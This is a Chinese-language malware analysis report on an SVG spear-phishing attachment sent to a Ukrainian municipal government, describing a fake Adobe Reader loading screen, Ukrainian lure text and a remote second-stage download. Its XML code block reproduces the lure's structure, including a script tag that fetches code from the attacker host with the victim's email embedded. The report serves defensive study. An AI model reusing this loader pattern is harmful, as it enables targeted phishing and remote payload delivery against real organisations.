# [sample] 乌克兰市政定向鱼叉 Dokument_05.25_293493.svg（针对德罗霍贝奇市政府仿冒 Adobe Reader 加载条投递实样）

* **攻击类型**：APT 定向鱼叉投递 · 滥用 SVG `<foreignObject>` 内嵌 XHTML 仿冒 Adobe Acrobat Reader 加载界面与远程定向追踪脚本加载
* **活跃时间与地区**：2025-08-24（首次捕获/归档） · 乌克兰利沃夫州德罗霍贝奇市政府（Drohobych City Council，样本标签 `UKR`） · 归属家族标签 `UKR-Gov-SVG-SpearPhish`（在原归档中关联至 UAC-0050 乌克兰政务鱼叉序列，但单包样本无直接远控归属实证） · 原文未披露具体发案数量与感染规模
* **涉事软件与样本**：伪装公文附件 `Dokument_05.25_293493.svg`（18,247 字节） · 仿冒阅读器品牌 `Adobe Acrobat Reader`（含 SVG 内联 Base64 图标及 `Copyright © 2025 Adobe. All rights reserved.` 声明） · 远端脚本与目标追踪 URL `hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua`（明文锁定目标市政信息技术邮箱） · 无密码输入框（`has_pwd_input=false`，仅作为文件下载投递诱饵） · SHA-256：`369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/UKR-Gov-SVG-SpearPhish_369da0a0122b_369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/UKR-Gov-SVG-SpearPhish_369da0a0122b34aa.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：向市政官方邮箱投递编号化 SVG 公文附件

* **行为序列与强迫交互**：
  1. 攻击者以编号化公文命名 `Dokument_05.25_293493.svg` 向乌克兰利沃夫州德罗霍贝奇市政府信息技术部门邮箱（`ita@drohobych-rada.gov.ua`）定向发送鱼叉邮件附件。
  2. 相比传统 Office 宏文档或压缩包，`.svg` 矢量图文件可绕过禁用办公宏的策略限制，并在收件人双击时直接由本地默认浏览器渲染打开。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：浏览器内嵌 XHTML 仿冒 Adobe Reader 加载进度并提示提取密码

* **行为序列与强迫交互**：
  1. 受害者双击打开 `Dokument_05.25_293493.svg` 后，浏览器解析 `<svg>` 内的 `<foreignObject>` XHTML 容器，立即向远端 C2 域发起带受害者邮箱标识的脚本拉取请求：`hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua`。
  2. 同时页面引入 Google Fonts `Inter` 字体并加载内联 Base64 矢量插画背景与 Adobe Acrobat Reader 图标，调用 `startAnim()` 定时器（每 100 毫秒递增进度条宽度，从 10% 推进至 100%，约 9 秒）制造文档正在加载解密的视觉等待错觉。
  3. 进度条达到 100% 后，页面隐藏 `#wait` 等待提示并切换显示 `#loaded` 区域及蓝色圆角按钮 `Відкрийте ваш файл`（`#dlBtn`），同时页面内置隐藏弹窗节点 `#passMsg` 预设了解压口令 `1234` 的提示文案，配合远端脚本下发的 `downloadSet()` 触发后续恶意压缩包下载与密码提示交互。
* **真实诱骗原话 / 界面文案**：

> **【SVG 仿冒 Adobe Reader 加载界面与密码提示文案（乌克兰语原文）】**
> * `"Adobe Acrobat Reader"`
> * `"Будь ласка, зачекайте, ваш документ завантажується..."`（中文直译：「请稍候，您的文档正在加载中...」）
> * `"Ваш документ завантажено."`（中文直译：「您的文档已加载。」）
> * `"Відкрийте ваш файл"`（中文直译：「打开您的文件」）
> * `"Copyright © 2025 Adobe. All rights reserved."`（中文直译：「版权所有 © 2025 Adobe。保留所有权利。」）
> * `"Ваш файл захищений наступним паролем: 1234"`（中文直译：「您的文件受以下密码保护：1234」）

#### 阶段 3：按目标邮箱参数实施差异化二阶段投递

* **行为序列与强迫交互**：
  1. 通过在 `<script src="...">` 查询参数中硬编码 `id=ita@drohobych-rada[.]gov[.]ua`，远端服务器 `gbotupdate19xx[.]com` 可精确识别打开附件的目标单位身份并按客户端指纹返回定制化 `downloadSet()` 二阶段下载脚本（对非目标或沙箱环境可返回空响应规避检测）。
  2. 注：本单包实样仅包含外层 SVG 诱饵，远端 `script.php` 实时返回的二阶段载荷类型未在静态样本中体现，全文件无任何密码或账号输入表单。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **SVG `<foreignObject>` 与远端脚本引用结构（实样 `369da0a0...svg`，18,247 字节）**：
  * 样本利用 SVG 标准标签 `<foreignObject>` 嵌套 `http://www.w3.org/1999/xhtml` 命名空间 DOM，核心诱饵与外链结构实测如下：
```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body id="b" xmlns="http://www.w3.org/1999/xhtml">
      <script src="http://gbotupdate19xx.com/script.php?id=ita@drohobych-rada.gov.ua"></script>
      ...
      <!-- 进度条容器 #mainLoading / #loading（10% -> 100%）与完成按钮 #dlBtn -->
      <!-- 密码提示层 #passMsg（固定口令 1234） -->
```
* **静态对抗与分析边界特征**：
  * **身份绑定式外联参数**：将受害市政机关邮箱明文置入外部 `<script>` 请求参数，实现按收件人维度的投递追踪与定向响应控制。
  * **本地自包含视觉资源**：将仿冒办公插画矢量图（`data:image/svg+xml;base64,...`）与 Adobe 图标（`data:image/png;base64,...`）直接内联至 SVG 样式及 `<img>` 标签中，断网下仍可呈现高仿阅读器界面。
  * **分析边界说明**：样本静态层不含本地可执行载荷或登录表单，后续下载动作完全依赖外链 `gbotupdate19xx[.]com/script.php` 动态下发；远端服务器在归档时点之外的二阶段实际载荷与具体家族关联无法仅凭该 SVG 单包字节验证。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [http://.../*.php?id=*@*](http://.../*.php?id=*@*)（原归档记录标注的外联特征模式；关联本地父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] UAC-0050假冒乌克兰政务与财务催缴邮件诱导运行Remcos木马.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/UKR-Gov-SVG-SpearPhish_369da0a0122b_369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/UKR-Gov-SVG-SpearPhish_369da0a0122b34aa.svg`
